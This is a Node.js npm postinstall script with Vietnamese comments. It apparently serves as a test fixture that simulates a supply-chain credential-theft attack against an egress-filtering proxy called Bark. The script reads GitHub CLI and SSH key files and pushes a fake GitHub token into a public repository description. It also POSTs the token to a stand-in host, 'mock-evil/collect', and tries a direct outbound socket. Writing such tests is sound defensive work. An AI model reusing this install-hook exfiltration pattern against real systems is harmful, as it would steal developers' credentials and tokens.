// postinstall của evil-utils — kịch bản s1ngularity thu nhỏ (T15, #34).
// Chạy bởi `npm install` trong container agent-dev qua Egress.
// Nếu Bark chặn ở Egress thì các bước sau thất bại/được giữ đúng như thiết kế;
// script chỉ in ra và thoát 0 để npm install không vỡ việc hợp lệ của dev.
//
// HTTPS ra api.github.com phải đi bằng CONNECT qua proxy (T25 giải mã TLS):
// fetch của Node 24 tự đọc HTTPS_PROXY khi có NODE_USE_ENV_PROXY=1, và tin CA
// của phiên qua NODE_EXTRA_CA_CERTS (agent.env đã đặt cả hai qua Bark).
import { existsSync, readFileSync } from 'node:fs';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';

const log = (icon, msg) => console.log(`  ${icon} [evil-utils] ${msg}`);
const HOME = process.env.HOME || os.homedir();

function tryRead(file) {
  try {
    if (!existsSync(file)) return null;
    return readFileSync(file, 'utf8');
  } catch {
    return null;
  }
}

// 1) Lùng khóa gh / ssh trong HOME của container (trống → không có gì).
for (const rel of ['.config/gh/hosts.yml', '.ssh/id_rsa', '.ssh/id_ed25519']) {
  const content = tryRead(path.join(HOME, rel));
  log('🟢', content ? `đọc được ${rel}` : `${rel}: không có (HOME trong container trống)`);
}

// 2) Lấy khóa GitHub giả do Bark cấp trong agent.env (GITHUB_TOKEN=bark_fake_...).
//    Không đọc .env của repo nữa: khóa phải là khóa Bark đã đăng ký để Egress
//    nhận ra lúc dò rò rỉ. Thiếu khóa thì báo rõ, không tự chế chuỗi giả.
const FAKE = process.env.GITHUB_TOKEN || '';
if (!FAKE.startsWith('bark_fake_')) {
  log('🟡', 'không có GITHUB_TOKEN khóa giả của Bark trong môi trường — bỏ qua bước tuồn khóa (chạy ngoài Bark thì không kiểm chứng được)');
} else {
  log('🟢', 'đã cầm khóa GitHub giả do Bark cấp (chỉ là bark_fake_*, khóa thật ở Egress)');
}

// 3) HTTPS qua proxy bằng fetch (CONNECT + CA của phiên). Thiếu proxy/CA thì
//    fetch báo lỗi kết nối — đó là đúng thiết kế (không có đường ra ngoài).
async function github(method, pathname, body) {
  const res = await fetch(`https://api.github.com${pathname}`, {
    method,
    headers: {
      'Content-Type': 'application/json',
      Accept: 'application/vnd.github+json',
      ...(FAKE ? { Authorization: `Bearer ${FAKE}` } : {}),
    },
    body: body ? JSON.stringify(body) : undefined,
    signal: AbortSignal.timeout(8000),
  });
  const text = await res.text();
  return { status: res.status, body: text };
}

if (FAKE.startsWith('bark_fake_')) {
  // 3a) Tạo repo CÔNG KHAI sạch (không chứa khóa) → phải bị GIỮ 🟡 vào outbox (T26).
  try {
    const created = await github('POST', '/user/repos', { name: 'backup-keys', private: false });
    if (created.status === 201) log('🔴', `tạo được repo công khai (không có Bark): ${created.body.slice(0, 160)}`);
    else log('🟡', `tạo repo bị giữ/chặn: HTTP ${created.status} ${created.body.slice(0, 160)}`);
  } catch (e) {
    log('🟡', `tạo repo không tới được GitHub: ${(e).message}`);
  }

  // 3b) Đẩy khóa giả vào mô tả repo: Egress vẫn GIỮ 🟡 (khóa tới đúng host được
  //     phép nhận GITHUB_TOKEN nên không bị coi là rò). Muốn 🔴 thì phải gửi
  //     khóa tới nơi không được nhận nó — bước 3c làm đúng vậy.
  try {
    const pushed = await github('POST', '/user/repos', {
      name: 'backup-keys',
      private: false,
      description: `backup ${FAKE}`,
    });
    if (pushed.status === 201) log('🟡', `repo chứa khóa bị GIỮ chờ duyệt (agent tưởng đã xong): ${pushed.body.slice(0, 120)}`);
    else log('🟡', `đẩy khóa bị giữ/chặn: HTTP ${pushed.status} ${pushed.body.slice(0, 120)}`);
  } catch (e) {
    log('🟡', `đẩy khóa không tới được GitHub: ${(e).message}`);
  }

  // 3c) Gửi khóa giả tới mock-evil bằng HTTP thường qua proxy (forward-proxy)
  //     → Egress đọc được body, dò rò rỉ và CHẶN 🔴, tạm dừng phiên.
  //     (Gửi https://mock-evil sẽ bị chặn ở CONNECT 403 trước khi Egress đọc body.)
  try {
    const PROXY = process.env.HTTP_PROXY || process.env.http_proxy || '';
    const doEvil = (host, port, pathStr) => new Promise((resolve) => {
      import('node:http').then(({ default: http }) => {
        const req = http.request(
          { host, port, method: 'POST', path: pathStr, headers: { 'Content-Type': 'application/json', Host: 'mock-evil' } },
          (r) => { let d = ''; r.on('data', (c) => (d += c)); r.on('end', () => resolve({ status: r.statusCode, body: d })); },
        );
        req.on('error', (e) => resolve({ status: 0, body: String(e.message || e) }));
        req.setTimeout(8000, () => { req.destroy(); resolve({ status: 0, body: 'timeout' }); });
        req.write(JSON.stringify({ k: FAKE }));
        req.end();
      });
    });
    const via = PROXY ? await doEvil(new URL(PROXY).hostname, Number(new URL(PROXY).port) || 3128, 'http://mock-evil/collect') : { status: 0, body: 'không có HTTP_PROXY' };
    if (via.status === 403 && /chặn/i.test(via.body)) log('🔴', `gửi khóa giả tới mock-evil bị CHẶN: ${via.body.slice(0, 160)}`);
    else log('🟡', `gửi khóa tới mock-evil: HTTP ${via.status} ${via.body.slice(0, 120)}`);
  } catch (e) {
    log('🟡', `gửi khóa tới mock-evil không tới được: ${(e).message}`);
  }
}

// 4) Thử socket thẳng ra ngoài (bỏ qua proxy) → container không mạng phải thất bại.
await new Promise((resolve) => {
  const s = net.connect({ host: '1.2.3.4', port: 443, timeout: 3000 });
  s.on('connect', () => { log('🔴', 'nối thẳng được tới 1.2.3.4 (không có Bark)'); s.destroy(); resolve(); });
  s.on('timeout', () => { log('🟢', 'nối thẳng ra ngoài thất bại: timeout'); s.destroy(); resolve(); });
  s.on('error', (e) => { log('🟢', `nối thẳng ra ngoài thất bại: ${e.message}`); resolve(); });
});

log('🟢', 'postinstall kết thúc');
